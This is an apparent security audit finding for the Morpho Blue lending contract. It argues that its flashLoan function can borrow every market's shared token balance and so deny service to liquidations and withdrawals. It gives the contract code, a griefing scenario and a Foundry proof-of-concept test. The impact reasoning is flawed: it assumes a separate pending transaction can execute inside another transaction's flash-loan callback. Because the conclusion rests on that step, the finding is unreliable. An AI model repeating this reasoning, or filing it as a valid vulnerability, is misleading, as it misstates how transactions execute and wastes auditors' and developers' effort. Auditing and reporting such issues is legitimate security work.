# FINDING M-2: Flash Loan Drains All Markets Simultaneously (Cross-Market DOS)

## Submission Fields

- **Target Asset**: Morpho Blue
- **Severity**: Medium
- **Likelihood**: Medium
- **Impact**: Medium

## Finding Title

Morpho.flashLoan() accesses the singleton's entire token balance across all markets, enabling temporary DOS of withdrawals and liquidations

## Finding Description

### Summary

`Morpho.flashLoan()` can borrow the entire token balance of the Morpho singleton, which includes supply liquidity and collateral from ALL markets using that token. During the flash loan callback, all markets sharing that token have zero actual liquidity, causing any concurrent withdraw, borrow, or liquidation to revert.

### Finding Description

In `morpho-blue/src/Morpho.sol`, lines 420-431:

```solidity
function flashLoan(address token, uint256 assets, bytes calldata data) external {
    require(assets != 0, ErrorsLib.ZERO_ASSETS);

    IERC20(token).safeTransfer(msg.sender, assets);
    // ^ Transfers from the ENTIRE singleton balance, not a specific market

    IMorphoFlashLoanCallback(msg.sender).onMorphoFlashLoan(assets, data);

    IERC20(token).safeTransferFrom(msg.sender, address(this), assets);
}
```

The flash loan has no market-scoping. If the Morpho singleton holds 1000 USDC from Market A's supply and 500 USDC from Market B's supply, a flash loan of 1500 USDC is valid and drains both markets to zero during the callback.

During this callback window:
- `withdraw()` for either market would pass accounting checks but revert at `safeTransfer` (insufficient balance)
- `borrow()` would similarly revert
- `liquidate()` would revert when trying to transfer collateral

### Impact

**Temporary denial of service for time-sensitive operations.** The most dangerous scenario:

1. Attacker flash loans the entire USDC balance from Morpho
2. During the callback window, a separate liquidation transaction is pending
3. The liquidation reverts because the actual USDC balance is zero
4. The underwater position worsens, creating more bad debt
5. The flash loan completes and returns the funds

Flash loans are free in Morpho, making repeated griefing nearly costless (only gas).

### Recommendation

Consider limiting flash loan amounts to the available liquidity of a specific market, or implementing a flash loan fee to make repeated griefing more expensive.

### PoC

```solidity
function test_PoC_M2_FlashLoanCrossMarketDOS() public {
    _supply(1_000e18); // Market 1

    ERC20Mock collat2 = new ERC20Mock();
    MarketParams memory mp2 = MarketParams({
        loanToken: address(loanToken),
        collateralToken: address(collat2),
        oracle: address(oracle),
        irm: address(irm),
        lltv: DEFAULT_TEST_LLTV
    });
    vm.prank(OWNER);
    morpho.createMarket(mp2);
    loanToken.setBalance(address(this), 500e18);
    morpho.supply(mp2, 500e18, 0, address(this), hex""); // Market 2

    uint256 totalBalance = loanToken.balanceOf(address(morpho)); // 1500e18

    // Flash loan the ENTIRE balance across both markets
    FlashLoanStateChecker checker = new FlashLoanStateChecker(
        address(morpho), id, address(loanToken)
    );
    loanToken.setBalance(address(checker), totalBalance);
    checker.executeFlashLoan(totalBalance);

    // During callback: balance was 0, accounting said 1000e18
    assertTrue(checker.recordedTotalSupply() > checker.recordedActualBalance());
}
```

**Result**: `PASS` - During the callback, Morpho's actual token balance is 0 while accounting shows 1000e18 in Market 1 alone.
